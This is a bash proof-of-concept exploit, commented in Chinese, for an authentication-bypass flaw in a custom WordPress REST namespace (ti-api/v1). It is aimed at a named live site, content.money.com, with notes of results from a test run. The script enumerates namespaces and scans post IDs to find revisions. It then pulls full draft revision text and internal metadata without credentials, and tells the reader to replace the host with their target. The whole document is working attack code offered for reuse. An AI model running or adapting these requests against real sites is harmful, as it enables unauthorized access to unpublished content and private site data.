#!/usr/bin/env bash
# WordPress 自研 REST 命名空间 ti-api/v1 —— 零鉴权读 revision 全文与内部 meta
# 实测环境：content.money.com（WordPress VIP，money2018 主题），2026-11-11
# 全程不带 Cookie/Token。请把 HOST 换成目标站。

HOST="content.money.com"
BASE="https://${HOST}/wp-json"

echo "== 0) 命名空间枚举：确认 ti-api 是否存在 =="
curl -sS "${BASE}/" | jq -r '.namespaces[]' 2>/dev/null || curl -sS "${BASE}/" | head -c 2000

echo
echo "== 1) 用列表端点定位真实文章 id（免鉴权） =="
curl -sS "${BASE}/ti-api/v1/posts?per_page=2&orderby=modified&order=desc&_fields=id,status,modified,slug"
# 实测返回：最新文章 id 5732318

echo
echo "== 2) 邻近 id 扫 revision（revision id 通常紧邻父文章 id） =="
POST_ID=5732318
for i in $(seq "${POST_ID}" $((POST_ID+40))); do
  r=$(curl -sS "${BASE}/ti-api/v1/posts/${i}?_fields=id,status,type,slug,title")
  case "$r" in
    *'"type":"revision"'*) echo "HIT id=${i}"; echo "$r";;
  esac
done
# 实测命中：5732320 / 5732322 / 5732324 → status=inherit, type=revision

echo
echo "== 3) 取修订版全文 + 内部 meta（context=edit） =="
REV_ID=5732320
curl -sS "${BASE}/ti-api/v1/posts/${REV_ID}?context=edit" \
  | jq '{id,status,type,author,slug,title:.title.rendered,raw_len:(.content.raw|length),meta}'
# 实测返回：200 / 39070B
#   status=inherit, type=revision, author=190097832
#   content.raw 长度 8808
#   meta 含 _acf_changed / ticp_network_id / ticp_post_id / ticp_post_author ...

echo
echo "== 4) 对照组：核心 wp/v2 对同一 revision 正确鉴权 =="
curl -sS -o /dev/null -w 'wp/v2 revisions -> HTTP %{http_code}\n' \
  "${BASE}/wp/v2/posts/${POST_ID}/revisions"
curl -sS "${BASE}/wp/v2/posts/${REV_ID}"
# 实测：401 {"code":"rest_cannot_read","message":"Sorry, you are not allowed to view revisions of this post."}
#       GET /wp-json/wp/v2/posts/5732320 -> 404 rest_post_invalid_id
